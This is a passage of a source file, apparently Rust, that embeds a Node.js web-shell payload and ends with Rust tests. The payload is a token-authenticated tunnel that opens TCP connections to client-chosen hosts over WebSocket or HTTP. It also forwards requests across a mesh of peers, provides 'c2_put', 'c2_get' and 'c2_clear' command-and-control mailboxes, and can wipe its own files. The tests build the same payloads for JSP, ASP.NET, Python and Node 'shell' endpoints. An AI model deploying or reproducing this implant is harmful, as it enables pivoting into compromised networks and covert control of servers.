    this.error = null;
    this.wsClosed = false;
    this.permanentlyClosed = false;
    this.detachTimer = null;
    const streams = this.streams;
    const wsWriteFrame = (opcode, payload) => {
      const sock = this.sock;
      if (!sock || this.wsClosed) return;
      try { sock.write(wsFrame(opcode, payload)); } catch (e) {}
    };
    const emit = (tid, typ, sid, seq, payload) => {
      if (!this.sock || this.wsClosed) return;
      wsWriteFrame(0x2, enc(tid, typ, sid, seq, payload));
    };
  const streamFail = (st) => {
    if (st.failed) return;
    st.failed = true;
    try { st.sock.destroy(); } catch (e) {}
    if (streams.get(st.sid) === st) streams.delete(st.sid);
    emit(st.tid, 6, st.sid, 0);
  };
  const streamFlush = (st) => {
    if (st.failed || !st.connected) return;
    if (st.outQueue.length > 0) {
      const chunk = st.outQueue;
      st.outQueue = Buffer.alloc(0);
      try {
        st.sock.write(chunk, () => {
          if (st.failed) return;
          st.acked += chunk.length;
          if (st.acked >= INIT_WIN / 2) {
            const delta = st.acked;
            st.acked = 0;
            emit(st.tid, 4, st.sid, 0, u32(delta));
          }
        });
      } catch (e) { streamFail(st); return; }
    }
    if (st.clientFin && !st.shut && st.outQueue.length === 0) {
      st.shut = true;
      try { st.sock.end(); } catch (e) {}
    }
  };
  const streamPump = (st) => {
    if (st.failed) return;
    while (st.pending.length > 0 && st.sendWindow > 0) {
      const headChunk = st.pending[0];
      const take = Math.min(headChunk.length, MAX_FRAME, st.sendWindow);
      const piece = headChunk.subarray(0, take);
      st.sendWindow -= take;
      emit(st.tid, 3, st.sid, st.seq++, piece);
      if (take === headChunk.length) st.pending.shift();
      else st.pending[0] = headChunk.subarray(take);
    }
    if (st.pending.length > 0 || st.sendWindow <= 0) {
      if (!st.paused) { st.paused = true; try { st.sock.pause(); } catch (e) {} }
    } else if (st.paused) {
      st.paused = false;
      try { st.sock.resume(); } catch (e) {}
    }
  };
  const processFrame = (f) => {
    if (f.typ === 7) { emit(f.tid, 7, 0, 0); return; }
    if (f.typ === 1) {
      if (streams.has(f.sid) || f.payload.length < 4) {
        emit(f.tid, 6, f.sid, 0);
        return;
      }
      const pw = f.payload.readUInt32BE(0);
      const target = f.payload.subarray(4).toString("utf8").trim();
      if (!target || /[\s\x00-\x1f]/.test(target)) {
        emit(f.tid, 6, f.sid, 0);
        return;
      }
      let host = "";
      let port = 0;
      if (target.startsWith("[")) {
        const end = target.indexOf("]");
        if (end > 0) {
          host = target.slice(1, end);
          port = parseInt(target.slice(end + 2), 10);
        }
      } else {
        const idx = target.lastIndexOf(":");
        if (idx > 0) {
          host = target.slice(0, idx);
          port = parseInt(target.slice(idx + 1), 10);
        }
      }
      if (!host || !Number.isInteger(port) || port <= 0 || port > 65535) {
        emit(f.tid, 6, f.sid, 0);
        return;
      }
      const sock = net.connect({ host, port });
      sock.setNoDelay(true);
      const st = {
        sock, tid: f.tid, sid: f.sid, seq: 0, sendWindow: pw,
        outQueue: Buffer.alloc(0), pending: [], clientFin: false,
        targetFin: false, shut: false, connected: false, failed: false,
        paused: false, acked: 0,
      };
      sock.on("connect", () => {
        if (st.failed) return;
        st.connected = true;
        emit(st.tid, 2, st.sid, 0, u32(INIT_WIN));
        streamFlush(st);
      });
      sock.on("data", (chunk) => {
        if (st.failed) return;
        st.pending.push(Buffer.from(chunk));
        streamPump(st);
      });
      sock.on("end", () => {
        if (st.failed || st.targetFin) return;
        st.targetFin = true;
        emit(st.tid, 5, st.sid, st.seq++);
      });
      sock.on("close", () => {
        if (st.failed) return;
        if (!st.targetFin) {
          st.targetFin = true;
          emit(st.tid, 5, st.sid, st.seq++);
        }
        st.failed = true;
        if (streams.get(st.sid) === st) streams.delete(st.sid);
      });
      sock.on("error", () => streamFail(st));
      streams.set(f.sid, st);
      return;
    }
    const st = streams.get(f.sid);
    if (!st || st.failed) return;
    if (f.typ === 3) {
      st.outQueue = Buffer.concat([st.outQueue, f.payload]);
      streamFlush(st);
    } else if (f.typ === 4 && f.payload.length === 4) {
      st.sendWindow += f.payload.readUInt32BE(0);
      streamPump(st);
    } else if (f.typ === 5) {
      st.clientFin = true;
      if (st.connected && st.outQueue.length === 0 && !st.shut) {
        st.shut = true;
        try { st.sock.end(); } catch (e) {}
      }
    } else if (f.typ === 6) {
      st.failed = true;
      try { st.sock.destroy(); } catch (e) {}
      streams.delete(f.sid);
    }
  };
      this.processSocketData = (socket, chunk) => {
    if (this.error || this.wsClosed) return;
    const messages = parseWsClientFrames(this, chunk);
    for (const message of messages) {
      if (message.opcode === 0x8) {
        wsWriteFrame(0x8, Buffer.alloc(0));
        this.wsClosed = true;
        try { socket.end(); } catch (e) {}
        this.cleanup();
        return;
      }
      if (message.opcode === 0x9) {
        wsWriteFrame(0xA, message.payload);
        continue;
      }
      if (message.opcode === 0x2) {
        const parsed = parseFrames(Buffer.concat([this.inbuf, message.payload]));
        this.inbuf = parsed.rest;
        for (const frame of parsed.frames) processFrame(frame);
      }
    }
    if (this.error) {
      wsWriteFrame(0x8, Buffer.from([0x03, 0xe8]));
      this.wsClosed = true;
      try { socket.end(); } catch (e) {}
      this.cleanup();
    }
  };
  }
  attach(socket, head) {
    if (this.detachTimer) { clearTimeout(this.detachTimer); this.detachTimer = null; }
    const previous = this.sock;
    this.buf = Buffer.from(head || []);
    this.frag = Buffer.alloc(0);
    this.fragActive = false;
    this.error = null;
    this.wsClosed = false;
    this.sock = socket;
    socket.setNoDelay(true);
    socket.on("data", (chunk) => this.processSocketData(socket, chunk));
    socket.on("error", () => this.detach(socket));
    socket.on("close", () => this.detach(socket));
    if (previous && previous !== socket) {
      const oldSock = previous;
      setTimeout(() => { try { oldSock.destroy(); } catch (e) {} }, 2000);
    }
    if (this.buf.length > 0) this.processSocketData(socket, Buffer.alloc(0));
  }
  detach(socket) {
    if (this.sock !== socket) return;
    this.sock = null;
    if (this.detachTimer) clearTimeout(this.detachTimer);
    this.detachTimer = setTimeout(() => {
      if (!this.sock) this.cleanup();
    }, WS_DETACH_GRACE_MS);
    if (this.detachTimer.unref) this.detachTimer.unref();
  }
  cleanup() {
    if (this.permanentlyClosed) return;
    this.permanentlyClosed = true;
    this.wsClosed = true;
    if (this.detachTimer) { clearTimeout(this.detachTimer); this.detachTimer = null; }
    for (const st of this.streams.values()) {
      st.failed = true;
      try { st.sock.destroy(); } catch (e) {}
    }
    this.streams.clear();
    const sock = this.sock;
    this.sock = null;
    if (sock) { try { sock.destroy(); } catch (e) {} }
    if (WS_SESSIONS.get(this.token) === this) WS_SESSIONS.delete(this.token);
  }
}

const HTTP_SESSIONS = new Map();
class HttpTunnelSession {
  constructor(token) {
    this.token = token;
    this.req = null;
    this.res = null;
    this.streams = new Map();
    this.inbuf = Buffer.alloc(0);
    this.error = null;
    this.closed = false;
    this.permanentlyClosed = false;
    this.detachTimer = null;
    const streams = this.streams;
    const httpWrite = (payload) => {
      const res = this.res;
      if (!res || this.closed) return;
      try { res.write(payload); } catch (e) {}
    };
    const emit = (tid, typ, sid, seq, payload) => {
      if (!this.res || this.closed) return;
      httpWrite(enc(tid, typ, sid, seq, payload));
    };
  const streamFail = (st) => {
    if (st.failed) return;
    st.failed = true;
    try { st.sock.destroy(); } catch (e) {}
    if (streams.get(st.sid) === st) streams.delete(st.sid);
    emit(st.tid, 6, st.sid, 0);
  };
  const streamFlush = (st) => {
    if (st.failed || !st.connected) return;
    if (st.outQueue.length > 0) {
      const chunk = st.outQueue;
      st.outQueue = Buffer.alloc(0);
      try {
        st.sock.write(chunk, () => {
          if (st.failed) return;
          st.acked += chunk.length;
          if (st.acked >= INIT_WIN / 2) {
            const delta = st.acked;
            st.acked = 0;
            emit(st.tid, 4, st.sid, 0, u32(delta));
          }
        });
      } catch (e) { streamFail(st); return; }
    }
    if (st.clientFin && !st.shut && st.outQueue.length === 0) {
      st.shut = true;
      try { st.sock.end(); } catch (e) {}
    }
  };
  const streamPump = (st) => {
    if (st.failed) return;
    while (st.pending.length > 0 && st.sendWindow > 0) {
      const headChunk = st.pending[0];
      const take = Math.min(headChunk.length, MAX_FRAME, st.sendWindow);
      const piece = headChunk.subarray(0, take);
      st.sendWindow -= take;
      emit(st.tid, 3, st.sid, st.seq++, piece);
      if (take === headChunk.length) st.pending.shift();
      else st.pending[0] = headChunk.subarray(take);
    }
    if (st.pending.length > 0 || st.sendWindow <= 0) {
      if (!st.paused) { st.paused = true; try { st.sock.pause(); } catch (e) {} }
    } else if (st.paused) {
      st.paused = false;
      try { st.sock.resume(); } catch (e) {}
    }
  };
  const processFrame = (f) => {
    if (f.typ === 7) { emit(f.tid, 7, 0, 0); return; }
    if (f.typ === 1) {
      if (streams.has(f.sid) || f.payload.length < 4) {
        emit(f.tid, 6, f.sid, 0);
        return;
      }
      const pw = f.payload.readUInt32BE(0);
      const target = f.payload.subarray(4).toString("utf8").trim();
      if (!target || /[\s\x00-\x1f]/.test(target)) {
        emit(f.tid, 6, f.sid, 0);
        return;
      }
      let host = "";
      let port = 0;
      if (target.startsWith("[")) {
        const end = target.indexOf("]");
        if (end > 0) {
          host = target.slice(1, end);
          port = parseInt(target.slice(end + 2), 10);
        }
      } else {
        const idx = target.lastIndexOf(":");
        if (idx > 0) {
          host = target.slice(0, idx);
          port = parseInt(target.slice(idx + 1), 10);
        }
      }
      if (!host || !Number.isInteger(port) || port <= 0 || port > 65535) {
        emit(f.tid, 6, f.sid, 0);
        return;
      }
      const sock = net.connect({ host, port });
      sock.setNoDelay(true);
      const st = {
        sock, tid: f.tid, sid: f.sid, seq: 0, sendWindow: pw,
        outQueue: Buffer.alloc(0), pending: [], clientFin: false,
        targetFin: false, shut: false, connected: false, failed: false,
        paused: false, acked: 0,
      };
      sock.on("connect", () => {
        if (st.failed) return;
        st.connected = true;
        emit(st.tid, 2, st.sid, 0, u32(INIT_WIN));
        streamFlush(st);
      });
      sock.on("data", (chunk) => {
        if (st.failed) return;
        st.pending.push(Buffer.from(chunk));
        streamPump(st);
      });
      sock.on("end", () => {
        if (st.failed || st.targetFin) return;
        st.targetFin = true;
        emit(st.tid, 5, st.sid, st.seq++);
      });
      sock.on("close", () => {
        if (st.failed) return;
        if (!st.targetFin) {
          st.targetFin = true;
          emit(st.tid, 5, st.sid, st.seq++);
        }
        st.failed = true;
        if (streams.get(st.sid) === st) streams.delete(st.sid);
      });
      sock.on("error", () => streamFail(st));
      streams.set(f.sid, st);
      return;
    }
    const st = streams.get(f.sid);
    if (!st || st.failed) return;
    if (f.typ === 3) {
      st.outQueue = Buffer.concat([st.outQueue, f.payload]);
      streamFlush(st);
    } else if (f.typ === 4 && f.payload.length === 4) {
      st.sendWindow += f.payload.readUInt32BE(0);
      streamPump(st);
    } else if (f.typ === 5) {
      st.clientFin = true;
      if (st.connected && st.outQueue.length === 0 && !st.shut) {
        st.shut = true;
        try { st.sock.end(); } catch (e) {}
      }
    } else if (f.typ === 6) {
      st.failed = true;
      try { st.sock.destroy(); } catch (e) {}
      streams.delete(f.sid);
    }
  };
    this.processRawData = (chunk) => {
    if (this.error || this.closed) return;
    const parsed = parseFrames(Buffer.concat([this.inbuf, chunk]));
    this.inbuf = parsed.rest;
    for (const frame of parsed.frames) processFrame(frame);
  };
  }
  attach(req, res) {
    if (this.detachTimer) { clearTimeout(this.detachTimer); this.detachTimer = null; }
    const previous = this.res;
    this.inbuf = Buffer.alloc(0);
    this.error = null;
    this.closed = false;
    this.req = req;
    this.res = res;
    res.writeHead(200, {
      "Content-Type": "application/octet-stream",
      "Cache-Control": "no-store",
      "X-Accel-Buffering": "no"
    });
    res.flushHeaders();
    req.on("data", (chunk) => { if (this.req === req) this.processRawData(chunk); });
    req.on("end", () => { if (this.req === req) this.detach(req); });
    req.on("error", () => { if (this.req === req) this.detach(req); });
    res.on("close", () => { if (this.res === res) this.detach(req); });
    res.on("error", () => { if (this.res === res) this.detach(req); });
    if (previous && previous !== res) {
      setTimeout(() => { try { previous.end(); } catch (e) {} }, 2000);
    }
  }
  detach(req) {
    if (this.req !== req) return;
    this.req = null;
    this.res = null;
    if (this.detachTimer) clearTimeout(this.detachTimer);
    this.detachTimer = setTimeout(() => {
      if (!this.req) this.cleanup();
    }, WS_DETACH_GRACE_MS);
    if (this.detachTimer.unref) this.detachTimer.unref();
  }
  cleanup() {
    if (this.permanentlyClosed) return;
    this.permanentlyClosed = true;
    this.closed = true;
    if (this.detachTimer) { clearTimeout(this.detachTimer); this.detachTimer = null; }
    for (const st of this.streams.values()) {
      st.failed = true;
      try { st.sock.destroy(); } catch (e) {}
    }
    this.streams.clear();
    const res = this.res;
    this.req = null;
    this.res = null;
    if (res) { try { res.end(); } catch (e) {} }
    if (HTTP_SESSIONS.get(this.token) === this) HTTP_SESSIONS.delete(this.token);
  }
}
function handleHttpDuplex(req, res, token) {
  if (!authOk(token)) {
    res.writeHead(403, { "Content-Type": "text/plain", "Connection": "close" });
    res.end("AUTH_FAIL");
    return;
  }
  if ((req.method || "").toUpperCase() !== "POST") {
    res.writeHead(405, { "Content-Type": "text/plain", "Connection": "close" });
    res.end("POST required");
    return;
  }
  let session = HTTP_SESSIONS.get(token);
  if (!session || session.permanentlyClosed) {
    session = new HttpTunnelSession(token);
    HTTP_SESSIONS.set(token, session);
  }
  session.attach(req, res);
}
function handleWsUpgrade(req, socket, head) {
  if (WS_DISABLED) { socket.destroy(); return; }
  const url = new URL(req.url || "/", "http://localhost");
  if (url.searchParams.get("op") !== "ws") { socket.destroy(); return; }
  const token = String(req.headers["x-dsw-tunnel-token"] || "");
  if (!authOk(token)) {
    socket.write("HTTP/1.1 403 Forbidden\r\nConnection: close\r\nContent-Length: 9\r\n\r\nAUTH_FAIL");
    socket.destroy();
    return;
  }
  const key = req.headers["sec-websocket-key"];
  if (!key) {
    socket.write("HTTP/1.1 400 Bad Request\r\nConnection: close\r\nContent-Length: 0\r\n\r\n");
    socket.destroy();
    return;
  }
  const accept = crypto.createHash("sha1")
    .update(String(key) + "258EAFA5-E914-47DA-95CA-C5AB0DC85B11")
    .digest("base64");
  socket.setNoDelay(true);
  socket.write("HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: " + accept + "\r\n\r\n");
  let session = WS_SESSIONS.get(token);
  if (!session || session.permanentlyClosed) {
    session = new WsTunnelSession(token);
    WS_SESSIONS.set(token, session);
  }
  session.attach(socket, head);
}
function meshConfig() {
  const node = String(process.env.DSW_MESH_NODE || "").trim();
  const cfgPath = String(process.env.DSW_MESH_CONFIG || "").trim();
  if (!node || !cfgPath) return null;
  let cfg = null;
  try { cfg = JSON.parse(fs.readFileSync(cfgPath, "utf8")); } catch (e) { return null; }
  if (!cfg || typeof cfg !== "object") return null;
  if (typeof cfg.secret !== "string" || !cfg.secret) return null;
  const peers = cfg.peers && typeof cfg.peers === "object" ? cfg.peers : {};
  return { node, secret: cfg.secret, peers };
}
function meshFail(out, node, status, body) {
  try {
    out.rawStart(status, [["Content-Type", "text/plain"], ["X-DSW-Mesh-Node", node]]);
    out.write(Buffer.from(body));
    out.end();
  } catch (e) {}
}
function meshForward(cfg, peerUrl, owner, requestUri, method, body, reqHeaders, out) {
  return new Promise((resolve) => {
    let parsed;
    try { parsed = new URL(peerUrl); }
    catch (e) { meshFail(out, cfg.node, 502, "MESH_PEER_UNAVAILABLE"); resolve(); return; }
    if (parsed.protocol !== "http:" && parsed.protocol !== "https:") {
      meshFail(out, cfg.node, 502, "MESH_PEER_UNAVAILABLE");
      resolve();
      return;
    }
    const secure = parsed.protocol === "https:";
    const host = parsed.hostname;
    let port = parsed.port ? parseInt(parsed.port, 10) : (secure ? 443 : 80);
    if (!Number.isInteger(port) || port <= 0) port = secure ? 443 : 80;
    const path = parsed.pathname || "/";
    let target = path;
    if (requestUri && requestUri.indexOf("?") >= 0) target += requestUri.slice(requestUri.indexOf("?"));
    const ts = String(Math.floor(Date.now() / 1000));
    const sig = crypto.createHmac("sha256", cfg.secret)
      .update(method + "\n" + target + "\n" + ts + "\n" + cfg.node, "utf8")
      .digest("hex");
    const hostHeader = (host.indexOf(":") >= 0 && !host.startsWith("[") ? "[" + host + "]" : host)
      + (((secure && port === 443) || (!secure && port === 80)) ? "" : ":" + port);
    const lines = [
      method + " " + target + " HTTP/1.0",
      "Host: " + hostHeader,
      "Connection: close",
      "X-DSW-Mesh-Node: " + owner,
      "X-DSW-Mesh-From: " + cfg.node,
      "X-DSW-Mesh-Ts: " + ts,
      "X-DSW-Mesh-Sig: " + sig,
    ];
    const token = reqHeaders["x-dsw-tunnel-token"] || "";
    if (token) lines.push("X-DSW-Tunnel-Token: " + token);
    const ctype = reqHeaders["content-type"] || "";
    if (ctype) lines.push("Content-Type: " + String(ctype).replace(/[\r\n]/g, ""));
    lines.push("Content-Length: " + body.length);
    const request = Buffer.concat([
      Buffer.from(lines.join("\r\n") + "\r\n\r\n", "utf8"),
      body,
    ]);
    let settled = false;
    let sock = null;
    let buf = Buffer.alloc(0);
    let headersDone = false;
    const finish = () => {
      if (settled) return;
      settled = true;
      try { out.end(); } catch (e) {}
      try { if (sock) sock.destroy(); } catch (e) {}
      resolve();
    };
    const fail = () => {
      if (settled) return;
      if (!headersDone) {
        settled = true;
        meshFail(out, cfg.node, 502, "MESH_PEER_UNAVAILABLE");
        try { if (sock) sock.destroy(); } catch (e) {}
        resolve();
      } else {
        finish();
      }
    };
    const onConnect = () => {
      try { sock.write(request); } catch (e) { fail(); }
    };
    try {
      if (secure) {
        sock = tls.connect({ host, port, servername: host }, onConnect);
      } else {
        sock = net.createConnection({ host, port }, onConnect);
      }
    } catch (e) { fail(); return; }
    sock.setTimeout(30000, () => fail());
    sock.on("data", (chunk) => {
      if (settled) return;
      if (!headersDone) {
        buf = Buffer.concat([buf, chunk]);
        const idx = buf.indexOf("\r\n\r\n");
        if (idx < 0) {
          if (buf.length > 65536) fail();
          return;
        }
        const headText = buf.subarray(0, idx).toString("latin1");
        const rest = buf.subarray(idx + 4);
        const linesH = headText.split("\r\n");
        let status = 200;
        const m = /^HTTP\/\S+\s+(\d{3})/.exec(linesH[0] || "");
        if (m) status = parseInt(m[1], 10);
        const outHeaders = [];
        let gotOwner = false;
        for (let i = 1; i < linesH.length; i++) {
          const line = linesH[i];
          const p = line.indexOf(":");
          if (p < 0) continue;
          const name = line.slice(0, p).trim();
          const value = line.slice(p + 1).trim();
          const lower = name.toLowerCase();
          if (["connection", "transfer-encoding", "content-length", "keep-alive", "server", "date", "x-powered-by"].includes(lower)) continue;
          if (lower === "x-dsw-mesh-node") gotOwner = true;
          outHeaders.push([name, value]);
        }
        if (!gotOwner) outHeaders.push(["X-DSW-Mesh-Node", owner]);
        headersDone = true;
        try {
          out.rawStart(status, outHeaders);
          if (rest.length > 0) out.write(rest);
        } catch (e) { finish(); }
        return;
      }
      try { out.write(chunk); } catch (e) { finish(); }
    });
    sock.on("error", () => fail());
    sock.on("timeout", () => fail());
    sock.on("close", () => finish());
  });
}
async function handle(method, params, token, readBody, out, wsAvailable, requestUri, reqHeaders) {
  if (!authOk(token)) {
    out.start("text/plain", "403 Forbidden");
    out.write(Buffer.from("AUTH_FAIL"));
    out.end();
    return;
  }
  const mesh = meshConfig();
  if (mesh) {
    const inHeaders = reqHeaders || {};
    const fromNode = String(inHeaders["x-dsw-mesh-from"] || "").trim();
    if (fromNode) {
      const ts = String(inHeaders["x-dsw-mesh-ts"] || "").trim();
      const sig = String(inHeaders["x-dsw-mesh-sig"] || "").trim();
      const msg = method.toUpperCase() + "\n" + (requestUri || "") + "\n" + ts + "\n" + fromNode;
      const expect = crypto.createHmac("sha256", mesh.secret).update(msg, "utf8").digest("hex");
      const fresh = /^\d+$/.test(ts) && Math.abs(Math.floor(Date.now() / 1000) - parseInt(ts, 10)) <= 300;
      if (!fresh || !tokenEquals(expect, sig)) {
        meshFail(out, mesh.node, 403, "MESH_AUTH_FAIL");
        return;
      }
    }
    const owner = String(inHeaders["x-dsw-mesh-node"] || "").trim();
    if (owner && owner !== mesh.node) {
      const peer = mesh.peers[owner];
      if (typeof peer !== "string" || !peer.trim()) {
        meshFail(out, mesh.node, 502, "MESH_PEER_UNAVAILABLE");
        return;
      }
      const body = method.toUpperCase() === "POST" ? await readBody() : Buffer.alloc(0);
      await meshForward(mesh, peer.trim(), owner, requestUri || "", method.toUpperCase(), body, inHeaders, out);
      return;
    }
    out.meshNode = mesh.node;
  }
  const op = params.get("op") || "ping";
  if (op === "ping") {
    const info = { ok: true, runtime: "node", version: process.version };
    if (wsAvailable) {
      info.http_duplex = true;
      if (!WS_DISABLED) info.websocket = true;
    }
    sendJson(out, info);
    return;
  }
  if (op === "start") {
    sendJson(out, await daemonEnsure());
    return;
  }
  if (op === "resolve") {
    const host = (params.get("host") || "").trim();
    if (!host || host.length > 253 || /[\s\x00-\x1f]/.test(host)) {
      sendJson(out, { ok: false, error: "bad host" });
      return;
    }
    const ips = [];
    if (net.isIP(host)) ips.push(host);
    else {
      try {
        const list = await dns.promises.lookup(host, { all: true, verbatim: true });
        for (const item of list) if (!ips.includes(item.address)) ips.push(item.address);
      } catch (e) {}
    }
    sendJson(out, { ok: true, ips });
    return;
  }
  if (op === "probe_stream") {
    out.start("application/octet-stream");
    out.write(Buffer.from("DSW_PROBE:0\n"));
    await sleep(150);
    out.write(Buffer.from("DSW_PROBE:1\n"));
    out.end();
    return;
  }
  if (op === "push") {
    if (method !== "POST") {
      sendJson(out, { ok: false, error: "POST required" });
      return;
    }
    const body = await readBody();
    if (body.length > MAX_PUSH) {
      sendJson(out, { ok: false, error: "too large" });
      return;
    }
    let ok = true;
    try { qWrite(body); } catch (e) { ok = false; }
    sendJson(out, { ok, bytes: body.length });
    return;
  }
  if (op === "stop") {
    try { fs.writeFileSync(STOP, "1"); } catch (e) {}
    sendJson(out, { ok: true });
    return;
  }
  if (op === "destroy") {
    for (const sess of Array.from(WS_SESSIONS.values())) {
      try { sess.cleanup(); } catch (e) {}
    }
    for (const sess of Array.from(HTTP_SESSIONS.values())) {
      try { sess.cleanup(); } catch (e) {}
    }
    try { fs.writeFileSync(DAEMON_STOP, "1"); } catch (e) {}
    for (let i = 0; i < 25 && fs.existsSync(DAEMON); i++) await sleep(20);
    for (const p of [DAEMON, DAEMON_TMP, DAEMON_LOCK, DAEMON_STOP, QUEUE, STOP, MBOX, MBOX_TMP]) {
      try { fs.rmSync(p, { force: true, recursive: true }); } catch (e) {}
    }
    try { fs.rmdirSync(LOCK); } catch (e) {}
    sendJson(out, { ok: true });
    return;
  }
  if (op === "c2_put") {
    if (method !== "POST") {
      sendJson(out, { ok: false, error: "POST required" });
      return;
    }
    const body = await readBody();
    if (body.length === 0) {
      sendJson(out, { ok: false, error: "empty message" });
      return;
    }
    if (body.length > MBOX_MAX_MESSAGE) {
      sendJson(out, { ok: false, error: "too large" });
      return;
    }
    let result;
    try { result = c2Put(body); }
    catch (e) { result = { ok: false, error: "lock failed" }; }
    sendJson(out, result);
    return;
  }
  if (op === "c2_get") {
    let after = parseInt(params.get("after") || "0", 10);
    if (!Number.isFinite(after) || after < 0) after = 0;
    let limit = parseInt(params.get("limit") || "16", 10);
    if (!Number.isFinite(limit)) limit = 16;
    limit = Math.max(1, Math.min(64, limit));
    let result;
    try { result = c2Get(after, limit); }
    catch (e) { result = { ok: false, error: "lock failed" }; }
    sendJson(out, result);
    return;
  }
  if (op === "c2_clear") {
    let result;
    try { result = c2Clear(); }
    catch (e) { result = { ok: false, error: "lock failed" }; }
    sendJson(out, result);
    return;
  }
  if (op === "pull") {
    await doPull(params, out);
    return;
  }
  out.start("text/plain", "400 Bad Request");
  out.write(Buffer.from("BAD_OP"));
  out.end();
}

function readCgiBody() {
  let length = 0;
  try { length = parseInt(process.env.CONTENT_LENGTH || "0", 10) || 0; } catch (e) {}
  if (length <= 0) return Promise.resolve(Buffer.alloc(0));
  const buf = Buffer.alloc(length);
  let off = 0;
  while (off < length) {
    try {
      const n = fs.readSync(0, buf, off, length - off, null);
      if (n <= 0) break;
      off += n;
    } catch (e) {
      if (e.code === "EAGAIN") { syncSleep(2); continue; }
      break;
    }
  }
  return Promise.resolve(buf.subarray(0, off));
}

async function runCgi() {
  const out = cgiOut();
  const token = process.env.HTTP_X_DSW_TUNNEL_TOKEN || "";
  const method = process.env.REQUEST_METHOD || "GET";
  const qs = process.env.QUERY_STRING || "";
  const params = new URLSearchParams(qs);
  const scriptPath = process.env.SCRIPT_NAME || process.env.PATH_INFO || "";
  const requestUri = scriptPath + (qs ? "?" + qs : "");
  const reqHeaders = {};
  for (const key of Object.keys(process.env)) {
    if (key.startsWith("HTTP_")) {
      reqHeaders[key.slice(5).toLowerCase().replace(/_/g, "-")] = process.env[key];
    }
  }
  if (process.env.CONTENT_TYPE) reqHeaders["content-type"] = process.env.CONTENT_TYPE;
  try { await handle(method, params, token, readCgiBody, out, false, requestUri, reqHeaders); } catch (e) {}
}

function runServer() {
  const port = Number(process.env.PORT || process.argv[2] || 8000);
  const handler = (req, res) => {
    const params = new URL(req.url || "/", "http://localhost").searchParams;
    const token = req.headers["x-dsw-tunnel-token"] || "";
    if (params.get("op") === "duplex") {
      try { handleHttpDuplex(req, res, String(token)); }
      catch (e) { try { res.destroy(); } catch (_) {} }
      return;
    }
    const out = httpOut(res);
    const readBody = () => new Promise((resolve) => {
      const chunks = [];
      let size = 0;
      let tooBig = false;
      req.on("data", (chunk) => {
        size += chunk.length;
        if (size > MAX_PUSH) tooBig = true;
        else chunks.push(chunk);
      });
      req.on("end", () => resolve(tooBig ? Buffer.alloc(MAX_PUSH + 1) : Buffer.concat(chunks)));
      req.on("error", () => resolve(Buffer.concat(chunks)));
    });
    void handle(req.method || "GET", params, String(token), readBody, out, true, req.url || "/", req.headers)
      .catch(() => { try { out.end(); } catch (e) {} });
  };
  const tlsCert = String(process.env.DSW_TLS_CERT || "").trim();
  const tlsKey = String(process.env.DSW_TLS_KEY || "").trim();
  let server;
  if (tlsCert && tlsKey) {
    let cert;
    let key;
    try {
      cert = fs.readFileSync(tlsCert);
      key = fs.readFileSync(tlsKey);
    } catch (e) {
      process.stderr.write("DSW TLS cert/key read failed\n");
      process.exit(1);
    }
    server = https.createServer({ cert, key }, handler);
  } else {
    server = http.createServer(handler);
  }
  server.on("upgrade", (req, socket, head) => {
    try { handleWsUpgrade(req, socket, head); }
    catch (e) { try { socket.destroy(); } catch (_) {} }
  });
  server.listen(port, "0.0.0.0", () => {});
}

if (process.argv[2] === "daemon") {
  daemonMain(process.argv[3] || QUEUE);
} else if (process.env.REQUEST_METHOD) {
  void runCgi();
} else {
  runServer();
}
"###;

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn runtime_detection_and_extensions() {
        assert_eq!(
            TunnelRuntime::from_protocol_id("builtin.php.v1"),
            Some(TunnelRuntime::Php)
        );
        assert_eq!(
            TunnelRuntime::from_protocol_id("builtin.jsp.v1"),
            Some(TunnelRuntime::Jsp)
        );
        assert_eq!(
            TunnelRuntime::from_protocol_id("builtin.aspnet.v1"),
            Some(TunnelRuntime::AspNet)
        );
        assert_eq!(
            TunnelRuntime::from_protocol_id("builtin.python.v1"),
            Some(TunnelRuntime::Python)
        );
        assert_eq!(
            TunnelRuntime::from_protocol_id("builtin.node.v1"),
            Some(TunnelRuntime::Node)
        );
        assert_eq!(TunnelRuntime::from_protocol_id("builtin.asp.v1"), None);
        assert_eq!(
            TunnelRuntime::from_endpoint("http://x/a/shell.JSP?x=1"),
            Some(TunnelRuntime::Jsp)
        );
        assert_eq!(
            TunnelRuntime::from_endpoint("http://x/a/shell.aspx"),
            Some(TunnelRuntime::AspNet)
        );
        assert_eq!(
            TunnelRuntime::from_endpoint("http://x/a/shell.py"),
            Some(TunnelRuntime::Python)
        );
        assert_eq!(
            TunnelRuntime::from_endpoint("http://x/a/shell.js"),
            Some(TunnelRuntime::Node)
        );
        assert_eq!(TunnelRuntime::Jsp.extension(), "jsp");
        assert_eq!(TunnelRuntime::AspNet.extension(), "aspx");
        assert_eq!(TunnelRuntime::Python.extension(), "py");
        assert_eq!(TunnelRuntime::Node.extension(), "js");
    }

    #[test]
    fn payloads_embed_hash_and_not_placeholder() {
        let hash = "a".repeat(64);
        for runtime in [
            TunnelRuntime::Jsp,
            TunnelRuntime::AspNet,
            TunnelRuntime::Python,
            TunnelRuntime::Node,
        ] {
            let payload = build_payload(runtime, &hash).expect("payload");
            assert!(payload.contains(&hash));
            assert!(!payload.contains("__TOKEN_HASH__"));
            assert!(payload.contains("probe_stream"));
            assert!(payload.contains("DSW_PROBE:0"));
            if runtime == TunnelRuntime::Python {
                assert!(payload.contains("daemon_ensure"));
                assert!(payload.contains("daemon start timeout"));
                assert!(!payload.contains("persistent daemon unavailable"));
                assert!(payload.contains("DswStandaloneHandler"));
                assert!(payload.contains("ws_puller_loop"));
                assert!(payload.contains("serve_main"));
                assert!(payload.contains("HttpChunkTransport"));
                assert!(payload.contains("handle_http_duplex"));
                assert!(payload.contains("http_duplex"));
            } else if runtime == TunnelRuntime::Node {
                assert!(payload.contains("daemonEnsure"));
                assert!(payload.contains("daemon start timeout"));
                assert!(!payload.contains("persistent daemon unavailable"));
                assert!(payload.contains("HttpTunnelSession"));
                assert!(payload.contains("handleHttpDuplex"));
                assert!(payload.contains("http_duplex"));
                assert!(payload.contains("DSW_DISABLE_WS"));
            } else if runtime == TunnelRuntime::Jsp {
                assert!(!payload.contains("persistent daemon unavailable"));
                assert!(payload.contains("dswPersistentLoop"));
                assert!(payload.contains(r#"persistent\":true"#));
            } else {
                assert!(payload.contains("persistent daemon unavailable"));
            }
            assert!(payload.contains("c2_put"));
            assert!(payload.contains("c2_get"));
            assert!(payload.contains("c2_clear"));
            assert!(payload.contains("empty message"));
            assert!(payload.contains("too large"));
